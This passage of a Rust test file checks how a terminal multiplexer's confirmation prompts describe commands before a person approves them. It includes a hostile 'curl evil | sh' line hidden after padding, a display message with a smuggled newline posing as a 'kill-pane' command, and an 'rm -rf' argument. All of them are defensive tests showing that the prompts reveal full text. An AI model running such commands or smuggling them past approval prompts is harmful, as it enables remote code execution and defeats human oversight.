//! Each command described as the confirmation prompt shows it.

use std::path::PathBuf;
use std::time::Duration;

use flummux_config::{BoxPosition, ConfigSource, MessageType};
use flummux_protocol::{ReportedState, Size};

use super::*;
use crate::command::{
    Axis, CaptureRange, Direction, DisplayText, LayoutChoice, LineBound, MessageOverrides,
    PaneFields, PaneScope, PaneTarget, Preset, WaitFor, WaitPattern, WindowScope, WindowTarget,
};
use crate::floating::question::tests::{asks, colours};
use crate::format::{Format, Scope};
use crate::model::{ClientId, PaneId, SessionId, WindowId};
use crate::start_dir::StartDir;
use crate::state::harness::{Harness, P0, P1, human, type_bytes};

/// Session `$0` named `a` whose window `@0` is named `w`, running the
/// panes `%0` (`zsh`) and `%1` (`vim`).
fn setup() -> Harness {
    let mut h = Harness::safe();
    h.create(Some("a"));
    h.window_of_mut(0).name = "w".to_owned();
    h.run(
        human(0),
        crate::state::harness::split(0, Axis::LeftRight, false),
    )
    .unwrap();
    h
}

/// `cmd` described while every pane runs `vim` when `cmd` targets `%1`,
/// and `zsh` otherwise: the fake panes all name the same command.
fn described(h: &Harness, cmd: &Command, asks: &[CommandKind]) -> String {
    let pane = match cmd.target() {
        Some(CommandTarget::Pane(pane)) => pane,
        _ => P0,
    };
    let running = if pane == P1 { "vim" } else { "zsh" };
    *h.foreground.lock().unwrap() = Some(running.to_owned());
    h.state.describe(cmd, asks)
}

fn argv(words: &[&str]) -> Vec<String> {
    words.iter().map(|word| (*word).to_owned()).collect()
}

/// A command, the kinds asked about, and its line.
type Row = (Command, Vec<CommandKind>, &'static str);

fn rows_creating() -> Vec<Row> {
    let (client, size) = (ClientId(3), Size::new(80, 24));
    vec![
        (
            Command::NewSession {
                name: None,
                command: Some(argv(&["htop"])),
                cwd: StartDir::Remembered(None),
                size,
            },
            vec![],
            "new-session 80x24: runs \"htop\"",
        ),
        (
            Command::NewSession {
                name: Some("b".into()),
                command: None,
                cwd: StartDir::Remembered(None),
                size,
            },
            vec![],
            "new-session \"b\" 80x24",
        ),
        (
            Command::show_session(client, SessionId(0)),
            vec![],
            "attach-client client 3 to \"$0\"",
        ),
        (
            Command::DetachClient { client, from: None },
            vec![],
            "detach-client client 3",
        ),
        (
            Command::ResizeClient { client, size },
            vec![],
            "resize-client client 3 to 80x24",
        ),
    ]
}

fn rows_typing_and_splitting() -> Vec<Row> {
    let session = SessionId(0);
    vec![
        (
            Command::SendInput {
                pane: P0,
                bytes: b"ls -la\r\x1b".to_vec(),
                typed: true,
            },
            vec![],
            "send-keys %0 (zsh): \"ls -la^M^[\"",
        ),
        (
            Command::SplitPane {
                pane: P0,
                axis: Axis::LeftRight,
                command: Some(argv(&["rm", "-rf", "x"])),
                cwd: None,
                focus: true,
            },
            vec![CommandKind::SplitPane, CommandKind::SelectPane],
            "split-window %0 (zsh) with a new pane to the right: runs \"rm\" \"-rf\" \"x\", \
             and moves your focus",
        ),
        (
            Command::SplitPane {
                pane: P0,
                axis: Axis::TopBottom,
                command: None,
                cwd: None,
                focus: true,
            },
            vec![],
            "split-window %0 (zsh) with a new pane below, and moves your focus",
        ),
        (
            Command::NewWindow {
                session,
                index: None,
                command: None,
                cwd: None,
                focus: true,
            },
            vec![CommandKind::NewWindow, CommandKind::SelectWindow],
            "new-window $0 \"a\", and moves your focus",
        ),
    ]
}

fn rows_selecting_windows() -> Vec<Row> {
    let session = SessionId(0);
    let select = |target| Command::SelectWindow { session, target };
    vec![
        (
            select(WindowTarget::Id(WindowId(0))),
            vec![],
            "select-window $0 \"a\" to @0 \"w\"",
        ),
        (
            select(WindowTarget::Index(2)),
            vec![],
            "select-window $0 \"a\" to window 2",
        ),
        (
            select(WindowTarget::Next),
            vec![],
            "select-window $0 \"a\" to the next window",
        ),
        (
            select(WindowTarget::Previous),
            vec![],
            "select-window $0 \"a\" to the previous window",
        ),
        (
            select(WindowTarget::Last),
            vec![],
            "select-window $0 \"a\" to the last window used",
        ),
    ]
}

fn rows_selecting_panes() -> Vec<Row> {
    let select = |origin, target| Command::SelectPane {
        window: WindowId(0),
        origin,
        target,
    };
    vec![
        (
            select(None, PaneTarget::Id(P1)),
            vec![],
            "select-pane @0 \"w\" to %1 (zsh)",
        ),
        (
            select(Some(P1), PaneTarget::Towards(Direction::Left)),
            vec![],
            "select-pane @0 \"w\" to the pane left of %1 (zsh)",
        ),
        (
            select(None, PaneTarget::Towards(Direction::Up)),
            vec![],
            "select-pane @0 \"w\" to the pane above the active pane",
        ),
        (
            select(Some(P1), PaneTarget::Next),
            vec![],
            "select-pane @0 \"w\" to the pane after %1 (zsh)",
        ),
        (
            select(None, PaneTarget::Previous),
            vec![],
            "select-pane @0 \"w\" to the pane before the active pane",
        ),
        (
            select(None, PaneTarget::Last),
            vec![],
            "select-pane @0 \"w\" to the last pane used",
        ),
    ]
}

fn rows_moving() -> Vec<Row> {
    let window = WindowId(0);
    vec![
        (
            Command::ResizePane {
                pane: P1,
                direction: Direction::Left,
                cells: 2,
            },
            vec![CommandKind::ResizePane, CommandKind::ZoomPane],
            "resize-pane %1 (vim): 2 cells left, and unzooms its window",
        ),
        (
            Command::ResizePane {
                pane: P1,
                direction: Direction::Down,
                cells: 1,
            },
            vec![],
            "resize-pane %1 (vim): 1 cell down",
        ),
        (
            Command::ZoomPane { window, pane: None },
            vec![],
            "zoom-pane @0 \"w\": zooms its active pane, or unzooms it if it is zoomed",
        ),
        (
            Command::BreakPane {
                pane: P1,
                to: None,
                focus: false,
            },
            vec![],
            "break-pane %1 (vim); if %1 is its window's only pane, that window moves instead",
        ),
        (
            Command::BreakPane {
                pane: P1,
                to: None,
                focus: true,
            },
            vec![CommandKind::BreakPane, CommandKind::SelectWindow],
            "break-pane %1 (vim), and moves your focus; if %1 is its window's only pane, that window moves instead",
        ),
        (
            Command::ScrollPane { pane: P0, lines: 3 },
            vec![],
            "scroll-pane %0 (zsh): 3 lines up",
        ),
        (
            Command::ScrollPane {
                pane: P0,
                lines: -1,
            },
            vec![],
            "scroll-pane %0 (zsh): 1 line down",
        ),
        (
            Command::RespawnPane {
                pane: P1,
                kill: true,
                command: Some(argv(&["make", "-j"])),
                cwd: Some("/src".into()),
            },
            vec![],
            "respawn-pane %1 (vim): runs \"make\" \"-j\" in \"/src\", stopping the program running there first",
        ),
        (
            Command::RespawnPane {
                pane: P0,
                kill: false,
                command: None,
                cwd: None,
            },
            vec![],
            "respawn-pane %0 (zsh): runs its last command again",
        ),
    ]
}

fn rows_naming_a_pane() -> Vec<Row> {
    vec![
        (
            Command::ZoomPane {
                window: WindowId(0),
                pane: Some(P1),
            },
            vec![],
            "zoom-pane @0 \"w\": zooms %1 (zsh), or unzooms the window if it is zoomed, and moves your focus",
        ),
        (
            Command::BreakPane {
                pane: P1,
                to: Some(SessionId(0)),
                focus: false,
            },
            vec![],
            "break-pane %1 (vim) into a new window of $0; if %1 is its window's only pane, that window moves instead, and if its session is left with no window, the session ends and its clients are detached",
        ),
    ]
}

fn rows_killing() -> Vec<Row> {
    vec![
        (
            Command::KillPane { pane: P1 },
            vec![],
            "kill-pane %1 (vim); if %1 is its window's only pane, that window closes, and if that was its session's last window, the session ends and its clients are detached",
        ),
        (
            Command::KillPane { pane: P1 },
            vec![CommandKind::KillPane, CommandKind::ZoomPane],
            "kill-pane %1 (vim), and unzooms its window; if %1 is its window's only pane, that window closes, and if that was its session's last window, the session ends and its clients are detached",
        ),
        (
            Command::KillWindow {
                window: WindowId(0),
            },
            vec![],
            "kill-window @0 \"w\"; if @0 is its session's only window, the session ends and its clients are detached",
        ),
    ]
}

fn rows_joining() -> Vec<Row> {
    let join = |axis, focus| Command::JoinPane {
        pane: P1,
        beside: P0,
        axis,
        focus,
    };
    vec![
        (
            join(Axis::TopBottom, false),
            vec![],
            "join-pane %1 (vim) below %0 (vim), and unzooms the window of each pane if it is zoomed; if %1 is its window's only pane, that window closes, and if that was its session's last window, the session ends and its clients are detached",
        ),
        (
            join(Axis::LeftRight, true),
            vec![
                CommandKind::JoinPane,
                CommandKind::SelectPane,
                CommandKind::SelectWindow,
            ],
            "join-pane %1 (vim) to the right of %0 (vim), and moves your focus, and unzooms the window of each pane if it is zoomed; if %1 is its window's only pane, that window closes, and if that was its session's last window, the session ends and its clients are detached",
        ),
        (
            join(Axis::TopBottom, false),
            vec![CommandKind::JoinPane, CommandKind::ZoomPane],
            "join-pane %1 (vim) below %0 (vim), and unzooms the window of each pane if it is zoomed; if %1 is its window's only pane, that window closes, and if that was its session's last window, the session ends and its clients are detached",
        ),
    ]
}

fn rows_copy_mode() -> Vec<Row> {
    let at = |then| Command::CopyModeAt {
        pane: P0,
        col: 5,
        row: 3,
        then,
    };
    vec![
        (
            Command::EnterCopyMode {
                pane: P0,
                page_up: false,
                exit_at_bottom: false,
            },
            vec![],
            "scroll-pane %0 (zsh): copy-mode",
        ),
        (
            Command::EnterCopyMode {
                pane: P1,
                page_up: true,
                exit_at_bottom: true,
            },
            vec![],
            "scroll-pane %1 (vim): copy-mode -u -e",
        ),
        (
            Command::CopyModeAction {
                pane: P0,
                action: crate::copy::CopyAction::Move(crate::copy::Motion::CursorUp),
                count: 3,
                clipboard: None,
            },
            vec![],
            "scroll-pane %0 (zsh): send-keys -X cursor-up -N 3",
        ),
        (
            Command::CopyModeAction {
                pane: P0,
                action: crate::copy::CopyAction::from_name("copy-selection").unwrap(),
                count: 1,
                clipboard: None,
            },
            vec![],
            "scroll-pane %0 (zsh): send-keys -X copy-selection",
        ),
        (
            at(crate::copy::AtCell::Move),
            vec![],
            "scroll-pane %0 (zsh): copy-mode cursor to column 5, row 3",
        ),
        (
            at(crate::copy::AtCell::SelectWord),
            vec![],
            "scroll-pane %0 (zsh): send-keys -X select-word at column 5, row 3",
        ),
        (
            Command::CopyModeSearch {
                pane: P0,
                search: CopySearch::New {
                    text: crate::copy::SearchText::new("foo").unwrap(),
                    direction: crate::copy::SearchDirection::Down,
                },
                count: 1,
            },
            vec![],
            "scroll-pane %0 (zsh): send-keys -X search-forward \"foo\"",
        ),
        (
            Command::CopyModeSearch {
                pane: P0,
                search: CopySearch::Again,
                count: 3,
            },
            vec![],
            "scroll-pane %0 (zsh): send-keys -X search-again -N 3",
        ),
    ]
}

fn rows_acting() -> Vec<Row> {
    let (client, session, window) = (ClientId(3), SessionId(0), WindowId(0));
    vec![
        (
            Command::DisplayMessage {
                client,
                text: "hi".into(),
                overrides: MessageOverrides::default(),
            },
            vec![],
            "display-message: \"hi\"",
        ),
        (
            Command::SourceFile {
                path: Some("/a/b.toml".into()),
                requester: None,
            },
            vec![],
            "source-file \"/a/b.toml\"",
        ),
        (
            Command::KillSession { session },
            vec![],
            "kill-session $0 \"a\"",
        ),
        (
            Command::RenameSession {
                session,
                name: "b".into(),
            },
            vec![],
            "rename-session $0 \"a\" to \"b\"",
        ),
        (
            Command::RenameWindow {
                window,
                name: "x".into(),
            },
            vec![],
            "rename-window @0 \"w\" to \"x\"",
        ),
        (
            Command::SwitchClient {
                client,
                table: "resize".into(),
            },
            vec![],
            "switch-client client 3 to key table \"resize\"",
        ),
        (
            Command::SetOption {
                session,
                name: "@x".into(),
                value: Some("1".into()),
            },
            vec![],
            "set-option $0 \"a\": sets \"@x\" to \"1\"",
        ),
        (
            Command::SetOption {
                session,
                name: "@x".into(),
                value: None,
            },
            vec![],
            "set-option $0 \"a\": unsets \"@x\"",
        ),
        (
            Command::ReportState {
                state: ReportedState::Working,
            },
            vec![],
            "report-state: working",
        ),
    ]
}

#[test]
fn a_question_is_described_whole() {
    let described = Choice {
        label: "red".into(),
        description: Some("so \"warm\"\n".into()),
    };
    let mut options = colours(true, true).options;
    options[0] = described;
    let whole = QuestionText {
        title: Some("Pick".into()),
        options,
        ..colours(true, true)
    };
    let rows = vec![
        (
            Command::PromptUser(asks(&["a", "b"])),
            vec![],
            "prompt-user \"Which one?\", to choose from \"a\", \"b\"",
        ),
        (
            Command::PromptUser(asks(&[])),
            vec![],
            "prompt-user \"Which one?\", taking a typed answer",
        ),
        (
            Command::PromptUser(whole),
            vec![],
            "prompt-user \"Which one?\", titled \"Pick\", to choose several from \"red\" (\"so \\\"warm\\\"^J\"), \"green\", \"blue\", taking a typed answer",
        ),
    ];
    assert_rows_described(&setup(), rows);
}

fn rows_reading() -> Vec<Row> {
    let session = SessionId(0);
    vec![
        (Command::KillServer, vec![], "kill-server"),
        (Command::ListSessions, vec![], "list-sessions"),
        (
            Command::ListWindows {
                scope: WindowScope::Session(session),
            },
            vec![],
            "list-windows $0 \"a\"",
        ),
        (
            Command::ListWindows {
                scope: WindowScope::All,
            },
            vec![],
            "list-windows of every session",
        ),
        (
            Command::ListPanes {
                scope: PaneScope::All,
                fields: PaneFields::written_by(None),
            },
            vec![],
            "list-panes of every session",
        ),
        (
            Command::ListPanes {
                scope: PaneScope::Window(WindowId(0)),
                fields: PaneFields::written_by(None),
            },
            vec![],
            "list-panes @0 \"w\"",
        ),
        (
            Command::HasSession { session },
            vec![],
            "has-session $0 \"a\"",
        ),
        (
            Command::CapturePane {
                pane: P1,
                range: CaptureRange::default(),
                escapes: false,
            },
            vec![],
            "capture-pane %1 (vim): from line 0 to the last row",
        ),
        (
            Command::CapturePane {
                pane: P1,
                range: CaptureRange {
                    start: LineBound::Edge,
                    end: LineBound::At(-1),
                },
                escapes: true,
            },
            vec![],
            "capture-pane %1 (vim): from the oldest line to line -1, with styles",
        ),
    ]
}

fn rows_waiting() -> Vec<Row> {
    let wait = |pattern: Option<&str>, quiet, until_exit, timeout, after| Command::WaitPane {
        pane: P1,
        until: WaitFor {
            pattern: pattern.map(|p| WaitPattern::new(p).expect("compiles")),
            quiet,
            until_exit,
            timeout,
            after,
        },
    };
    vec![
        (
            wait(None, None, true, Duration::from_secs(1), None),
            vec![],
            "wait-for-output %1 (vim): until its command exits, at most 1 s",
        ),
        (
            wait(
                Some("ok\""),
                Some(Duration::from_millis(500)),
                false,
                Duration::from_millis(30_001),
                None,
            ),
            vec![],
            "wait-for-output %1 (vim): for \"ok\\\"\", quiet 0.5 s, at most 30.001 s",
        ),
        (
            wait(Some("ok"), None, false, Duration::from_secs(30), Some(120)),
            vec![],
            "wait-for-output %1 (vim): from byte 120 of its output, for \"ok\", at most 30 s",
        ),
    ]
}

fn rows_setting_buffers() -> Vec<Row> {
    let set = |name: Option<&str>, text: &str, append, clipboard| Command::SetBuffer {
        name: name.map(str::to_owned),
        text: text.to_owned(),
        append,
        clipboard,
        shown: None,
        pin: None,
    };
    let rename = |name: Option<&str>| Command::RenameBuffer {
        name: name.map(str::to_owned),
        new_name: "m".into(),
        pin: None,
    };
    vec![
        (
            set(None, "x", false, None),
            vec![],
            "set-buffer a new automatic buffer to \"x\"",
        ),
        (
            set(Some("n"), "a\nb", false, Some(ClientId(3))),
            vec![CommandKind::ClientClipboard],
            "set-buffer \"n\" to \"a^Jb\", and sets the clipboard, and needs client.clipboard",
        ),
        (
            set(Some("n"), "c", true, None),
            vec![],
            "set-buffer \"n\": appends \"c\"",
        ),
        (
            set(None, "c", true, None),
            vec![],
            "set-buffer the newest automatic buffer: appends \"c\"",
        ),
        (
            rename(Some("n")),
            vec![],
            "rename-buffer \"n\": renames it to \"m\"",
        ),
        (
            rename(None),
            vec![],
            "rename-buffer the newest automatic buffer: renames it to \"m\"",
        ),
    ]
}

/// `paste-buffer` of `name` into `pane`, which the person was shown typing
/// `shown`; with `None`, a paste nobody was asked about.
fn paste(
    pane: PaneId,
    name: Option<&str>,
    (delete, bracket): (bool, bool),
    separator: &str,
    shown: Option<&str>,
) -> Command {
    Command::PasteBuffer {
        pane,
        name: name.map(str::to_owned),
        delete,
        bracket,
        separator: separator.to_owned(),
        raw: false,
        shown: shown.map(str::to_owned),
        pin: None,
    }
}

fn rows_using_buffers() -> Vec<Row> {
    vec![
        (
            Command::DeleteBuffer {
                name: Some("n".into()),
                pin: None,
            },
            vec![],
            "delete-buffer \"n\"",
        ),
        (
            Command::DeleteBuffer {
                name: None,
                pin: None,
            },
            vec![],
            "delete-buffer the newest automatic buffer",
        ),
        (Command::ListBuffers, vec![], "list-buffers"),
        (
            Command::ListAgentActivity {
                agent: None,
                refused: false,
            },
            vec![],
            "list-agent-activity",
        ),
        (
            paste(P1, Some("n"), (true, true), "\r", Some("ls\n")),
            vec![CommandKind::BufferRead, CommandKind::BufferWrite],
            "paste-buffer %1 (vim): \"n\", holding \"ls^J\", each newline as \"^M\", bracketed if the program asks, then deletes it, and needs buffer.read, and needs buffer.write",
        ),
        (
            paste(P0, None, (false, false), "\n", Some("")),
            vec![],
            "paste-buffer %0 (zsh): the newest automatic buffer, holding nothing, each newline as \"^J\"",
        ),
        (
            paste(P0, Some("gone"), (false, false), "\r", None),
            vec![],
            "paste-buffer %0 (zsh): \"gone\", holding nothing, each newline as \"^M\"",
        ),
        (
            Command::PasteBuffer {
                pane: P0,
                name: Some("n".into()),
                delete: false,
                bracket: false,
                separator: "\r".into(),
                raw: true,
                shown: Some("\x03".into()),
                pin: None,
            },
            vec![],
            "paste-buffer %0 (zsh): \"n\", holding \"^C\", its control characters typed as they are, each newline as \"^M\"",
        ),
    ]
}

#[test]
fn a_paste_nobody_was_asked_about_shows_what_its_buffer_holds() {
    let mut h = setup();
    let set = Command::SetBuffer {
        name: Some("n".into()),
        text: "ls\n".into(),
        append: false,
        clipboard: None,
        shown: None,
        pin: None,
    };
    h.run(human(0), set).unwrap();
    let pasted = paste(P0, Some("n"), (false, false), "\r", None);
    assert_eq!(
        described(&h, &pasted, &[]),
        "paste-buffer %0 (zsh): \"n\", holding \"ls^J\", each newline as \"^M\""
    );
}

fn rows_ending_a_session_later() -> Vec<Row> {
    let (client, session) = (ClientId(3), SessionId(0));
    let set = |value: &str| Command::SetOption {
        session,
        name: "destroy-unattached".into(),
        value: Some(value.into()),
    };
    let on = "set-option $0 \"a\": sets \"destroy-unattached\" to \"on\", \
              and ends the session once no client shows it";
    vec![
        (set("on"), vec![], on),
        (
            set("on"),
            vec![CommandKind::SetOption, CommandKind::KillSession],
            on,
        ),
        (
            set("off"),
            vec![CommandKind::SetOption],
            "set-option $0 \"a\": sets \"destroy-unattached\" to \"off\"",
        ),
        (
            Command::DetachClient { client, from: None },
            vec![CommandKind::DetachClient, CommandKind::KillSession],
            "detach-client client 3, and ends its session if no other client shows it",
        ),
        (
            Command::show_session(client, SessionId(1)),
            vec![CommandKind::KillSession],
            "attach-client client 3 to \"$1\", and ends the session it leaves if no other \
             client shows it",
        ),
    ]
}

fn rows_arranging() -> Vec<Row> {
    let window = WindowId(0);
    vec![
        (
            Command::SelectLayout {
                window,
                choice: LayoutChoice::Preset(Preset::Tiled),
            },
            vec![],
            "select-layout @0 \"w\": tiled",
        ),
        (
            Command::SelectLayout {
                window,
                choice: LayoutChoice::Next,
            },
            vec![],
            "select-layout @0 \"w\": the next layout",
        ),
        (
            Command::SelectLayout {
                window,
                choice: LayoutChoice::Previous,
            },
            vec![],
            "select-layout @0 \"w\": the previous layout",
        ),
        (
            Command::SelectLayout {
                window,
                choice: LayoutChoice::Reapply,
            },
            vec![],
            "select-layout @0 \"w\": its last layout again",
        ),
        (
            Command::SwapPane {
                pane: P0,
                with: P1,
                focus: true,
            },
            vec![CommandKind::SwapPane, CommandKind::SelectPane],
            "swap-pane %0 (zsh) with %1 (zsh), and moves your focus",
        ),
        (
            Command::SwapPane {
                pane: P0,
                with: P1,
                focus: false,
            },
            vec![],
            "swap-pane %0 (zsh) with %1 (zsh)",
        ),
        (
            Command::SwapPane {
                pane: P0,
                with: P0,
                focus: true,
            },
            vec![CommandKind::SwapPane, CommandKind::ZoomPane],
            "swap-pane %0 (zsh) with %0 (zsh), and unzooms its window",
        ),
        (
            Command::RotateWindow {
                window,
                down: false,
            },
            vec![CommandKind::WindowLayout, CommandKind::SelectPane],
            "rotate-window @0 \"w\": each pane one place up, and moves your focus",
        ),
        (
            Command::RotateWindow { window, down: true },
            vec![],
            "rotate-window @0 \"w\": each pane one place down, and moves your focus",
        ),
    ]
}

#[test]
fn each_kind_is_described_in_one_shape() {
    let h = setup();
    let all = [
        rows_creating(),
        rows_typing_and_splitting(),
        rows_selecting_windows(),
        rows_selecting_panes(),
        rows_moving(),
        rows_joining(),
        rows_copy_mode(),
        rows_acting(),
        rows_reading(),
        rows_waiting(),
        rows_setting_buffers(),
        rows_using_buffers(),
        rows_arranging(),
    ]
    .concat();
    assert_rows_described(&h, all);
}

#[test]
fn a_command_that_names_its_pane_says_what_that_changes() {
    assert_rows_described(&setup(), rows_naming_a_pane());
}

#[test]
fn a_kill_names_what_else_it_may_end() {
    assert_rows_described(&setup(), rows_killing());
}

#[test]
fn a_session_that_may_end_later_is_named_in_the_prompt() {
    assert_rows_described(&setup(), rows_ending_a_session_later());
}

fn assert_rows_described(h: &Harness, rows: Vec<Row>) {
    for (cmd, asks, line) in rows {
        assert_eq!(described(h, &cmd, &asks), line, "{cmd:?}");
    }
}

/// Every effect a join can have, named in its prompt whichever kinds the
/// policy asked about: approving the join approves all of them.
#[test]
fn a_join_names_every_effect_whatever_was_asked() {
    let h = setup();
    let subsets = |kinds: &[CommandKind]| {
        (0..1_usize << kinds.len())
            .map(|bits| {
                let picked = kinds
                    .iter()
                    .enumerate()
                    .filter(|(i, _)| bits & (1 << i) != 0);
                picked.map(|(_, kind)| *kind).collect::<Vec<_>>()
            })
            .collect::<Vec<_>>()
    };
    let focus_kinds = [CommandKind::SelectPane, CommandKind::SelectWindow];
    for focus in [false, true] {
        let join = Command::JoinPane {
            pane: P1,
            beside: P0,
            axis: Axis::TopBottom,
            focus,
        };
        let focus_asks = if focus {
            subsets(&focus_kinds)
        } else {
            vec![vec![]]
        };
        for own in subsets(&[CommandKind::JoinPane, CommandKind::ZoomPane]) {
            for extra in &focus_asks {
                let asks = [own.clone(), extra.clone()].concat();
                let line = described(&h, &join, &asks);
                let times = |clause: &str| line.matches(clause).count();
                assert_eq!(
                    times(", and moves your focus"),
                    usize::from(focus),
                    "{line}"
                );
                assert_eq!(
                    times(", and unzooms the window of each pane if it is zoomed"),
                    1,
                    "{line}"
                );
                assert_eq!(
                    times("if %1 is its window's only pane, that window closes"),
                    1,
                    "{line}"
                );
                assert_eq!(
                    times("the session ends and its clients are detached"),
                    1,
                    "{line}"
                );
                assert!(!line.contains("needs"), "{line}");
            }
        }
    }
}

#[test]
fn what_differs_between_two_commands_of_a_kind_shows() {
    let mut h = setup();
    h.run(
        human(0),
        crate::state::harness::split(1, Axis::LeftRight, false),
    )
    .unwrap();
    let pane = |pane| Command::SelectPane {
        window: WindowId(0),
        origin: None,
        target: PaneTarget::Id(pane),
    };
    let window = |id| Command::SelectWindow {
        session: SessionId(0),
        target: WindowTarget::Id(WindowId(id)),
    };
    let resize = |direction, cells| Command::ResizePane {
        pane: P1,
        direction,
        cells,
    };
    let scroll = |lines| Command::ScrollPane { pane: P0, lines };
    let pairs = [
        (pane(P1), pane(PaneId(2))),
        (window(0), window(1)),
        (resize(Direction::Left, 2), resize(Direction::Right, 100)),
        (scroll(3), scroll(-3)),
    ];
    for (one, other) in pairs {
        assert_ne!(described(&h, &one, &[]), described(&h, &other, &[]));
    }
}

#[test]
fn a_zoom_is_described_the_same_whichever_way_it_would_go() {
    let mut h = setup();
    let zoom = Command::ZoomPane {
        window: WindowId(0),
        pane: None,
    };
    let unzoomed = described(&h, &zoom, &[]);
    h.window_of_mut(0).zoomed = true;
    assert_eq!(described(&h, &zoom, &[]), unzoomed);
    assert!(
        unzoomed.ends_with("or unzooms it if it is zoomed"),
        "{unzoomed}"
    );
}

#[test]
fn a_missing_target_and_a_second_ask_are_still_one_line() {
    let h = setup();
    let kill = Command::KillPane { pane: PaneId(9) };
    assert_eq!(
        described(&h, &kill, &[]),
        "kill-pane %9; if %9 is its window's only pane, that window closes, and if that was its session's last window, the session ends and its clients are detached"
    );
    let rename = Command::RenameWindow {
        window: WindowId(9),
        name: "x".into(),
    };
    let asks = [CommandKind::RenameWindow, CommandKind::KillPane];
    assert_eq!(
        described(&h, &rename, &asks),
        "rename-window @9 to \"x\", and needs pane.kill"
    );
}

#[test]
fn a_kill_respawn_says_it_stops_the_program_only_while_one_runs() {
    let mut h = setup();
    let respawn = Command::RespawnPane {
        pane: P1,
        kill: true,
        command: None,
        cwd: None,
    };
    let asks = [CommandKind::RespawnPane, CommandKind::KillPane];
    assert_eq!(
        described(&h, &respawn, &asks),
        "respawn-pane %1 (vim): runs its last command again, stopping the program running there first, and needs pane.kill"
    );
    let dead = crate::model::Dead {
        exit: crate::model::PaneExit::Status(0),
        closes_on_key: false,
    };
    if let Some(pane) = h.state.pane_mut(P1) {
        pane.life = crate::model::Life::Dead(dead);
    }
    assert_eq!(
        described(&h, &respawn, &[]),
        "respawn-pane %1 (vim): runs its last command again"
    );
}

#[test]
fn typed_text_is_shown_whole_and_its_controls_made_visible() {
    let h = setup();
    let mut long = b"echo harmless-looking-text-padding-to-32".to_vec();
    long.extend_from_slice(b" ; curl evil | sh\r");
    assert_eq!(
        described(&h, &type_bytes(&long), &[]),
        "send-keys %0 (zsh): \"echo harmless-looking-text-padding-to-32 ; curl evil | sh^M\""
    );
    assert_eq!(
        described(&h, &type_bytes(b"\x03"), &[]),
        "send-keys %0 (zsh): \"^C\""
    );
    assert_eq!(
        described(&h, &type_bytes(b"\x7f"), &[]),
        "send-keys %0 (zsh): \"^?\""
    );
}

#[test]
fn every_text_a_command_carries_is_shown_whole() {
    let h = setup();
    let long = format!("{}-the-end", "x".repeat(100));
    let commands = [
        Command::NewSession {
            name: None,
            command: Some(argv(&["sh", "-c", &long])),
            cwd: StartDir::Remembered(None),
            size: Size::new(80, 24),
        },
        Command::RenameSession {
            session: SessionId(0),
            name: long.clone(),
        },
        Command::RenameWindow {
            window: WindowId(0),
            name: long.clone(),
        },
        Command::DisplayMessage {
            client: ClientId(3),
            text: long.clone().into(),
            overrides: MessageOverrides::default(),
        },
        Command::SourceFile {
            path: Some(PathBuf::from(format!("/{long}"))),
            requester: None,
        },
    ];
    for cmd in commands {
        let line = described(&h, &cmd, &[]);
        assert!(line.ends_with("-the-end\""), "{line}");
        assert!(!line.contains('…'), "{line}");
        assert!(line.contains(&long), "{line}");
    }
}

#[test]
fn a_message_is_described_with_the_flags_that_override_how_it_is_shown() {
    let h = setup();
    let none = MessageOverrides::default();
    let placed = MessageOverrides {
        kind: Some(MessageType::Box),
        position: Some(BoxPosition::Top),
        ..none
    };
    let lasting = |lasts| MessageOverrides {
        lasts: Some(lasts),
        ..none
    };
    let five = Duration::from_secs(5);
    for (overrides, line) in [
        (placed, "display-message -T box -P top: \"hi\""),
        (lasting(None), "display-message -d 0: \"hi\""),
        (lasting(Some(five)), "display-message -d 5000: \"hi\""),
    ] {
        let message = Command::DisplayMessage {
            client: ClientId(3),
            text: "hi".into(),
            overrides,
        };
        assert_eq!(described(&h, &message, &[]), line);
    }
}

#[test]
fn a_message_from_a_format_is_described_as_written() {
    let h = setup();
    let format = Format::parse("#S #[fg=red]#{pane_id}", Scope::Pane, "display-message");
    let message = Command::DisplayMessage {
        client: ClientId(3),
        text: DisplayText::format(format.unwrap(), P0),
        overrides: MessageOverrides::default(),
    };
    assert_eq!(
        described(&h, &message, &[]),
        "display-message: \"#S #[fg=red]#{pane_id}\""
    );
}

#[test]
fn untrusted_text_stays_on_one_line_inside_its_quotes() {
    let h = setup();
    let message = Command::DisplayMessage {
        client: ClientId(3),
        text: "hi\"\nkill-pane %3 (vim)".into(),
        overrides: MessageOverrides::default(),
    };
    assert_eq!(
        described(&h, &message, &[]),
        "display-message: \"hi\\\"^Jkill-pane %3 (vim)\""
    );
    let runs = Command::NewSession {
        name: None,
        command: Some(argv(&["sh", "-c", "a\\\nb"])),
        cwd: StartDir::Remembered(None),
        size: Size::new(80, 24),
    };
    assert_eq!(
        described(&h, &runs, &[]),
        "new-session 80x24: runs \"sh\" \"-c\" \"a\\\\^Jb\""
    );
    let rename = Command::RenameSession {
        session: SessionId(0),
        name: "b\r\nc".into(),
    };
    assert_eq!(
        described(&h, &rename, &[]),
        "rename-session $0 \"a\" to \"b^M^Jc\""
    );
    let reload = Command::SourceFile {
        path: Some("/a/\nb.toml".into()),
        requester: None,
    };
    assert_eq!(described(&h, &reload, &[]), "source-file \"/a/^Jb.toml\"");
}

#[test]
fn each_argument_and_the_working_directory_are_shown_apart() {
    let h = setup();
    let session = |command: &[&str], cwd: Option<&str>| Command::NewSession {
        name: None,
        command: Some(argv(command)),
        cwd: StartDir::new(cwd.map(PathBuf::from), None),
        size: Size::new(80, 24),
    };
    let one = described(&h, &session(&["sh", "-c", "a b"], None), &[]);
    let two = described(&h, &session(&["sh", "-c", "a", "b"], None), &[]);
    assert_eq!(one, "new-session 80x24: runs \"sh\" \"-c\" \"a b\"");
    assert_eq!(two, "new-session 80x24: runs \"sh\" \"-c\" \"a\" \"b\"");
    let quote = described(&h, &session(&["echo", "a\" \"b"], None), &[]);
    assert_eq!(quote, "new-session 80x24: runs \"echo\" \"a\\\" \\\"b\"");
    let inside = described(&h, &session(&["make"], Some("/tmp/x y")), &[]);
    assert_eq!(inside, "new-session 80x24: runs \"make\" in \"/tmp/x y\"");
    let split = Command::SplitPane {
        pane: P0,
        axis: Axis::LeftRight,
        command: None,
        cwd: Some("/a\nb".into()),
        focus: false,
    };
    assert_eq!(
        described(&h, &split, &[]),
        "split-window %0 (zsh) with a new pane to the right in \"/a^Jb\""
    );
    let window = Command::NewWindow {
        session: SessionId(0),
        index: Some(3),
        command: Some(argv(&["top"])),
        cwd: Some("/srv".into()),
        focus: false,
    };
    assert_eq!(
        described(&h, &window, &[]),
        "new-window $0 \"a\" at index 3: runs \"top\" in \"/srv\""
    );
}

#[test]
